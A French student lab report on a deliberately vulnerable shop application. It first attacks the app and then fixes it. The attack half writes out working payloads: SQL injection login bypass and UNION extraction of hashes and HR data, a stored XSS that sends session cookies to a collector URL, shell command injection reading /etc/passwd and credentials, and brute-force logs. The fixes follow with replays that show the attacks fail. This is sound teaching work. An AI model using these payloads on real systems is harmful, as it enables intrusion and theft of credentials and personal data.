# Lab 9 — Injection : Hack & Fix (ShopLab)

**Étudiant :** Oussama Habiballah
**Module :** Introduction à la Sécurité des Systèmes (GI2) — Pr. Mohammed Nasri
**Environnement :** Docker Compose — `injlab-web` (boutique + SSH), `injlab-db` (MySQL 8), `injlab-attaquant`, `injlab-pma` (phpMyAdmin).

> **Note de méthode.** Ce compte rendu a été entièrement **réécrit à partir d'une exécution réelle** de l'environnement (`docker compose up`, attaques rejouées en ligne de commande avec `curl` et les scripts du lab). Les sorties ci-dessous sont des relevés authentiques ; les traces brutes sont dans [`rapport/captures-cli/`](captures-cli/) et mes captures d'écran de la séance dans [`rapport/captures/`](captures/). L'application a d'abord été remise à zéro (`docker compose down -v`) pour partir d'un état vulnérable propre.

---

## Exercice 1 — Hack

### 1. Contournement de la connexion par injection SQL

Le login concatène la saisie : `… WHERE username = '$u' AND password = '<md5($p)>'`.

**Payload** (champ *Nom d'utilisateur*, mot de passe laissé vide) :
```
' OR '1'='1' -- 
```
**Résultat réel :**
```
HTTP/1.1 302 Found
Location: index.php
-> accès admin.php : "Console d'administration"
```
La condition `OR '1'='1'` rend le `WHERE` toujours vrai et `-- ` commente la vérification du mot de passe : la première ligne de la table (`admin`) est renvoyée, je suis authentifié **administrateur sans mot de passe**.

### 2. Recherche → UNION et exfiltration cross-base

La recherche concatène aussi : `SELECT nom, description FROM produits WHERE nom LIKE '%$q%'` (2 colonnes affichées).

**a) Nombre de colonnes** — `clavier' ORDER BY 3 -- ` :
```
Erreur SQL : Unknown column '3' in 'order clause'
```
→ `ORDER BY 2` passe, `ORDER BY 3` échoue : **2 colonnes**.

**b) Comptes et hachés** — `zzz' UNION SELECT username, password FROM utilisateurs -- ` :
```
admin   5f4dcc3b…        bob     ab4f63f9…        david   e10adc39…
alice   23206deb…        carla   0d107d09…
```
> Hachés MD5 **tronqués** dans ce rapport public (données fictives du lab).

**c) Autres bases** — `zzz' UNION SELECT schema_name,'' FROM information_schema.schemata -- ` :
```
information_schema   performance_schema   app   rh
```
La base **`rh`** apparaît.

**d) Structure de `rh.employes`** :
```
id int | nom varchar | poste varchar | cin varchar | rib varchar | salaire decimal
```

**e) Exfiltration de la base RH** — `zzz' UNION SELECT nom, CONCAT(cin,' | ',rib,' | ',salaire) FROM rh.employes -- ` :
```
Nadia Bennani       [CIN masqué] | [RIB masqué] | [salaire masqué]
Karim Idrissi       [CIN masqué] | [RIB masqué] | [salaire masqué]
Salma Haddad        [CIN masqué] | [RIB masqué] | [salaire masqué]
Youssef El Amrani   [CIN masqué] | [RIB masqué] | [salaire masqué]
```
> Valeurs **masquées** dans ce rapport public — l'UNION renvoie bien les quatre lignes avec CIN, RIB et salaire en clair (données RH fictives du lab).

Des **CIN, RIB et salaires** sortent d'une base (`rh`) qui n'a aucun rapport avec la boutique : le compte MySQL `webapp` est sur-privilégié (droits sur `app` **et** `rh`).

### 3. Cassage des MD5

Les mots de passe sont en **MD5 non salé**. Cassage hors ligne avec le dictionnaire du lab (`attaquant/passwords.txt`) :
```
admin  5f4dcc3b… -> password      carla  0d107d09… -> letmein
alice  23206deb… -> soleil        david  e10adc39… -> 123456
bob    ab4f63f9… -> azerty
```
Les mots de passe retrouvés sont des mots de dictionnaire triviaux. MD5 est une fonction **rapide et sans sel** : un simple dictionnaire retrouve les mots de passe en une fraction de seconde (les tables arc-en-ciel contiennent déjà ces hachés).

### 4. XSS stockée et vol de session

Le livre d'or affiche les messages **tels quels** (`echo $r['message'];`). Payload publié :
```html
<script>new Image().src='http://localhost:8081/collect.php?c='+encodeURIComponent(document.cookie)</script>
```
Rechargé depuis le livre d'or, le message revient **non échappé** dans le HTML — le script s'exécute chez chaque visiteur. Et le cookie de session est posé **sans `HttpOnly`** :
```
Set-Cookie: PHPSESSID=…; path=/
```
`document.cookie` est donc lisible par le JavaScript : le `PHPSESSID` de l'admin part vers `collect.php`, puis il suffit de recoller ce cookie dans son navigateur et d'ouvrir `admin.php` pour **détourner la session sans mot de passe**. (Capture du rejeu dans `captures/`.)

### 5. Injection de commande

L'outil Diagnostic exécute `shell_exec("ping -c 1 " . $cible)`. En enchaînant avec `;` :
```
127.0.0.1 ; id                 -> uid=33(www-data) gid=33(www-data) groups=33(www-data)
127.0.0.1 ; cat /var/www/html/inc.php   -> mysqli_connect('db','webapp','webapp123','app')
127.0.0.1 ; cat /etc/passwd    -> root, alice, bob, carla, david, webadmin (shell /bin/bash)
```
> *Remarque :* l'énoncé parle de `config.php` ; dans cette version du lab les identifiants de base sont dans `inc.php` (même résultat : `webapp` / `webapp123`).

Le `;` permet d'enchaîner une **seconde commande** arbitraire après le `ping`. On récupère les identifiants de la base et la liste des comptes système.

### 6. Brute force SSH

Avec les utilisateurs du `/etc/passwd` et le dictionnaire du lab :
```
[*] 5 utilisateur(s) : alice, bob, carla, david, webadmin
[+] TROUVÉ  alice : soleil
[+] TROUVÉ  bob : azerty
[+] TROUVÉ  carla : letmein
[+] TROUVÉ  david : 123456
[+] TROUVÉ  webadmin : motdepasse
[*] Terminé : 5 compte(s) compromis.
```
Réutiliser les comptes de `/etc/passwd` est efficace parce que ce sont de **vrais utilisateurs** acceptant l'authentification SSH par mot de passe, et que leurs mots de passe sont faibles. Le compte `backup` (mot de passe fort) ne figure pas dans l'ensemble brute-forcé et **résiste**.

### 7. Brute force du formulaire de connexion

```
[*] Cible http://web/login.php  utilisateur=alice  (15 essais)
[+] TROUVÉ  alice : soleil
```
Trouvé en **4 requêtes** : le formulaire n'impose **aucune** limite de tentatives, rien ne ralentit l'attaque.

---

## Exercice 2 — Fix (défense en profondeur)

Chaque correctif est déployé depuis `web/app-fix/`, puis l'attaque est **rejouée** pour prouver qu'elle échoue.

### Fix 1 & 2 — Injection SQL : requêtes préparées
Rejeu du contournement sur le login corrigé :
```
HTTP 200 (pas de redirection)   « Identifiants invalides »
```
Et la recherche lie la saisie comme paramètre (`… WHERE nom LIKE ?`). Démonstration directe de la requête préparée avec la charge UNION comme **valeur** → **0 ligne**, aucun haché exfiltré.

> **Problème :** la saisie était concaténée au SQL. **Cause :** mélange code/données. **Solution :** requêtes préparées (`mysqli_prepare` + `bind_param`) — la base reçoit la structure séparément des valeurs.

> **Remarque honnête (observée à l'exécution).** Tel qu'il est livré, `web/app-fix/recherche.php` appelle `mysqli_prepare(db(), …)` sans conserver la connexion ; sous **PHP 8.0.46** cela lève « MySQL server has gone away » à l'exécution. L'injection reste neutralisée (la requête échoue au lieu de fuiter), et conserver le handle (`$c = db(); mysqli_prepare($c, …)`) renvoie « Aucun résultat. » comme attendu. Le correctif du login, lui, fonctionne tel quel.

### Fix — Base de données : moindre privilège
Après `fix-droits.sql`, rejeu de l'UNION cross-base sur la recherche **encore vulnérable** :
```
SELECT command denied to user 'webapp'@'…' for table 'employes'
```
Même injectée, la base `rh` n'est plus lisible. `SHOW GRANTS` confirme : `webapp` n'a plus que `SELECT, INSERT, UPDATE, DELETE ON app.*`.

> **Problème :** une faille applicative donnait accès à **toutes** les bases. **Cause :** compte MySQL sur-privilégié. **Solution :** droits minimaux sur `app` seulement, cloisonnement des bases.

### Fix 3 — Mots de passe : MD5 → bcrypt
Après `fix-motdepasse.sql`, les hachés deviennent bcrypt (`$2y$10$…`) et le login corrigé vérifie avec `password_verify`.

> **Problème :** MD5 non salé, cassable instantanément. **Cause :** fonction rapide + pas de sel → tables arc-en-ciel. **Solution :** bcrypt (salé, lent) via `password_hash` / `password_verify`.

### Fix 4 — XSS & vol de session
Rejeu du payload `<script>` sur le livre d'or corrigé :
```
rendu : &lt;script&gt;alert(1)&lt;/script&gt;        (affiché comme du texte)
Set-Cookie: PHPSESSID=…; path=/; HttpOnly; SameSite=Lax
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'
```
Le script ne s'exécute plus, et `document.cookie` ne voit plus le `PHPSESSID` (`HttpOnly`) : le vol de session échoue.

> **Problème :** message affiché tel quel + cookie lisible en JS. **Cause :** pas d'échappement en sortie ; cookie sans `HttpOnly`. **Solution :** échappement (`htmlspecialchars`), cookie `HttpOnly` + `SameSite`, et **CSP** en défense en profondeur.

### Fix 5 — Injection de commande
Rejeu de `127.0.0.1 ; cat /etc/passwd` sur le diagnostic corrigé :
```
Cible invalide : saisissez une adresse IP ou un nom d'hôte
```
`filter_var(…, FILTER_VALIDATE_IP)` valide l'entrée et `escapeshellarg` échappe l'argument : impossible d'enchaîner une commande.

> **Problème :** la saisie partait telle quelle au shell. **Cause :** concaténation dans une commande système. **Solution :** validation stricte (liste blanche IP/hôte) + `escapeshellarg` ; idéalement, éviter le shell.

### Fix 6 & 7 — Brute force : verrouillage + captcha
Rejeu du brute force du login après correction :
```
[!] Bloqué sur 'azerty' (protection active) — brute force stoppé.
```
Le login corrigé compte les échecs **par IP** (captcha après 3 essais, verrouillage 60 s après 5) et `password_verify` (lent) ralentit chaque tentative.

> **Problème :** essais illimités et rapides. **Cause :** aucune limite côté serveur. **Solution :** limitation de tentatives + captcha sur une clé non réinitialisable (IP), et vérification lente. *Pour SSH :* authentification par clés, `fail2ban`, pas de mots de passe faibles.

---

## Conclusion

ShopLab montre comment plusieurs failles classiques s'enchaînent : une injection SQL donne l'accès admin puis exfiltre une base RH entière (car le compte est sur-privilégié), les MD5 non salés tombent au dictionnaire, une XSS stockée vole la session (cookie sans `HttpOnly`), une injection de commande livre les identifiants et les comptes système, et l'absence de limite ouvre le brute force. Chaque faille se corrige par une mesure ciblée — requêtes préparées, moindre privilège, bcrypt, échappement + `HttpOnly` + CSP, validation d'entrée + `escapeshellarg`, et limitation de tentatives — et le rejeu après correction confirme, à chaque fois, que l'attaque échoue.
